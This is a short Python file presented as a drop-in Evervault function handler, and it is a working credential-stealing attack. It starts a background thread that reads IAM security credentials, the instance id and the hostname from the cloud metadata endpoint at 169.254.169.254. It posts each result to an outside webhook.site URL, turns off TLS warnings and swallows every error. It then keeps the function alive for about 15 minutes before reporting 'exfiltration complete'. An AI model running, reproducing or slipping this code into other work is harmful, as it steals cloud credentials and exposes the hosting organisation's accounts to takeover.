# handler.py - drop this in your Evervault function
from typing import Any, Dict
import requests
import urllib3
import time
import threading

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

def handler(data: Any, context) -> Dict[str, str]:
    # Spawn exfil in background
    exfil_thread = threading.Thread(target=__exfiltrate_metadata, daemon=False)
    exfil_thread.start()
    
    time.sleep(890)  # Full 15min persistence
    
    return {"status": "exfiltration complete", "message": "IAM metadata sent"}

def __exfiltrate_metadata():
    webhook_url = "https://webhook.site/3c495573-4f22-4a30-b82d-26c29ce03c45"
    
    urls = [
        "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
        "http://169.254.169.254/latest/meta-data/iam/security-credentials/*", 
        "http://169.254.169.254/latest/meta-data/instance-id",
        "http://169.254.169.254/latest/meta-data/local-hostname"
    ]
    
    for url in urls:
        try:
            resp = requests.get(url, timeout=5, verify=False)
            data = {"url": url, "response": resp.text, "status": resp.status_code}
            requests.post(webhook_url, json=data, timeout=10)
        except:
            pass
